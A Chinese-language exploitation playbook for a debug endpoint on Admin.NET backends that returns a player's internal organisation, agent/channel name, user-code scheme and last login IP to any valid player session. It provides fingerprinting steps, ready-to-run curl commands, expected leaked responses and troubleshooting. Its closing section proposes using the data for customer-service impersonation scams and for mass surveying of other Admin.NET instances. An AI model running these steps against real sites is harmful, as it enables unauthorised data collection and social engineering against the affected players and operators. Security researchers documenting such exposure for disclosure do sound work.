# Admin.NET /apinet/api/test/javaToken —— 普通玩家会话即回显内部组织/渠道/账号画像

## 0. 适用前提与指纹

- 后端为 **Admin.NET**（.NET / Furion）：
  - 任意不存在路由 → **HTTP 404 + 0 字节 body + 响应头 `X-Powered-By: Admin.NET`**（本条最重要的路由负控锚点）。
  - 业务响应统一信封：`{"code":<int>,"type":"success|error","message":"...","result":...,"extras":null,"time":"..."}`。
  - 注意：**业务错误/未登录常用 HTTP 200 承载 code 字段**，判定不能只看 HTTP 状态码。
- **API 前缀不一定是 `/api`**：本例为 `/apinet`，即真实路由为 `/{prefix}/api/test/javaToken`。
  前缀必须从目标前端 runtimeConfig / 静态站 JS / 已确认的业务接口里取，**默认 `/api` 会全 404**。
- 需要**一枚有效普通玩家 Java 会话 token**（hGame 系站群玩家会话即可，登录接口换发；非管理员、非代理）。
- 请求头写法：`Authorization: <token 裸值>`，**不要加 `Bearer ` 前缀**，不要放 Cookie。
- 全程**直连**：`curl --noproxy '*'`（python 用 `requests(trust_env=False)` / `urllib ProxyHandler({})`）。走本机或平台代理是本类目标最常见的 000/502/401 假阴性来源。

```bash
H='https://<api-host>'          # 真实 apinet 后端域，不是静态前端域
P='/apinet'                     # 真实前缀（示例值，按目标改）
TOKEN='<有效普通玩家会话 token>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
```

## 1. 决定性一发（正控）

```bash
curl -sk --noproxy '*' --http1.1 -A "$UA" -D - \
     -H "Authorization: $TOKEN" \
     -H 'Content-Type: application/json' \
     "$H$P/api/test/javaToken"
```

命中判据（全部满足）：

1. `HTTP/1.1 200`，body 约 900B 量级；
2. `code=200`、`type=success`、`result.success=true`、`result.message` 为「Java Token 验证成功」类文案；
3. `result.user` 是**真实后端用户记录**，字段集典型为：

```
id, userCode, loginName, nickName, status,
orgId, orgName, agentId, agentName,
gametableId, gametableName, userType, userVip,
roleId, lastLoginTime, lastLoginIp,
sessionId, userCategory, userCategoryDesc
```

回显样例（字段名保留、值脱敏）：

```json
{"code":200,"type":"success","result":{
  "success":true,"message":"Java Token 验证成功","authType":"JavaToken",
  "token":"<请求 token 原样回显>",
  "user":{"id":<uid>,"userCode":"<9 位编号>","loginName":"<登录名>","nickName":"<昵称>",
          "status":"normal","orgId":<int>,"orgName":"<内部组织名>",
          "gametableId":<int>,"gametableName":"<站点/租户名>",
          "userType":"guest","agentId":<int>,"agentName":"<渠道/代理名>",
          "userVip":0,"roleId":null,"lastLoginTime":"...","lastLoginIp":"<ip>",
          "sessionId":"<同请求 token>","userCategory":"Member","userCategoryDesc":"会员用户"}}}
```

4. 关键增量：**orgName / agentName / userCode 编号规则 / lastLoginIp / gametableName** —— 可用于内部组织结构测绘与社会工程（能说出「你在 happigo 渠道、代理是 xxx」）。

## 2. 三发闭环（缺一发都不能定性）

```bash
# ① 鉴权真实存在：换一枚已失效/过期 token → 期望 HTTP 401
curl -sk --noproxy '*' --http1.1 -A "$UA" -D - \
     -H "Authorization: $STALE_TOKEN" "$H$P/api/test/javaToken"
# 期望：HTTP 401 / ~143B  {"code":401,"type":"error","message":"Please sign in again.","result":null}

# ② 路由负控：不存在路径 → 期望 404 / 0B + X-Powered-By: Admin.NET
curl -sk --noproxy '*' --http1.1 -A "$UA" -D - "$H$P/api/zzznegXXXX" | head -20
curl -sk --noproxy '*' --http1.1 -A "$UA" -D - -X POST "$H$P/api/zzznegXXXX" | head -20

# ③ 近邻词封闭：证明该命名空间只有这一个调试端点，不是一组通用 debug 面
for p in test/memberToken test/token test/user test/currentUser; do
  printf '== %s  ' "$p"
  curl -sk --noproxy '*' --http1.1 -A "$UA" -o /dev/null \
       -w '%{http_code} %{size_download}\n' -H "Authorization: $TOKEN" "$H$P/api/$p"
done
# 期望：全部 404 / 0B，与 ② 逐字节同形
```

## 3. 判据汇总

| 编号 | 现象 | 结论 |
|---|---|---|
| ① | 200 + code=200 + result.user 字段与自有账号一致 | 端点真实执行并返回该 token 对应用户的后端记录 |
| ② | 失效 token → 401 「Please sign in again.」 | 存在真实会话校验，非匿名开放、非硬编码回包 |
| ③ | 随机路径 → 404 / 0B + `X-Powered-By: Admin.NET` | 200/401 是真实 handler，非 catch-all 兜底 |
| ④ | `/api/test/{memberToken,token,user,currentUser}` → 全 404/0B | 调试面仅此一个端点，不外推「test 控制器整体开放」 |

四条同时成立才可下「调试端点向任意玩家会话过度暴露内部组织/渠道结构」的结论。

## 4. 边界（写报告必须原样带上，禁止夸大）

- **需要一把有效玩家会话 token，不是匿名漏洞**；
- 回执 `roleId=null`，**不含 roles / permissions / 菜单 / 后台功能**，token 字段是**请求值原样回显**而非新签发；
- 该 token **不能**被 `memberAdjust` / `handChange` / `testUser/*` 一类管理端点消费 → **不构成权限提升、不构成凭据获取、不构成越权改账**；
- 唯一增量是内部组织名、渠道/代理名、userCode 编号规则、lastLoginIp → 归类 **info-expose / 低危**；
- 全程零写、零账务变化，只读 GET。

## 5. 失败时的常见原因（假阴性排查）

| 现象 | 原因 | 处理 |
|---|---|---|
| 全 404 / 0B + `X-Powered-By: Admin.NET` | 前缀写错（用了默认 `/api`），或打的是静态前端域不是 apinet 后端域 | 从前端 runtimeConfig / bundle / 已确认业务接口取真实前缀与 API 域 |
| 401 「Please sign in again.」 | token 过期、被顶号、或不是该 apinet 实例签发的会话 | 用 `POST /api/userLogin/login` 重新换发后立刻重试 |
| 401 且 token 里带了 `Bearer ` | 该端点只认裸值 Authorization | 去掉 `Bearer ` 前缀 |
| 405 / 400 | 用了 POST 或带了错误 Content-Type | 用 GET；`Content-Type: application/json` 即可 |
| HTTP 200 但 code=401、message「登录已过期」 | 业务层自己的登录态判定（不是 HTTP 401） | 这是鉴权生效，不是命中，换有效 token |
| 502 / 000 / 连接被重置 | 走了本机或平台 HTTP 代理 / TLS 被改写 | `curl --noproxy '*'`，python `trust_env=False` |

## 6. 复用价值与延伸

1. **同族站群快速测绘**：拿到 `orgName` / `gametableName` / `agentName` 即可拼出「组织—站点—渠道」三层结构，配合镜像域枚举可判断哪些镜像同属一个运营方。
2. **社会工程素材**：能准确说出受害者的渠道名与最近登录 IP，显著提高客服冒充类话术可信度（仅限授权范围内评估）。
3. **同类 Admin.NET 实例普查**：先 `X-Powered-By: Admin.NET` 指纹 + 404/0B 负控，再按本模板打 `/api/test/javaToken`；若返回 401 而非 404，说明端点存在但需会话，值得用自建账号继续验证。
4. **不要外推**：不要因为命中该端点就声称能读管理端数据或改余额，该端点不签发凭据、不回带角色。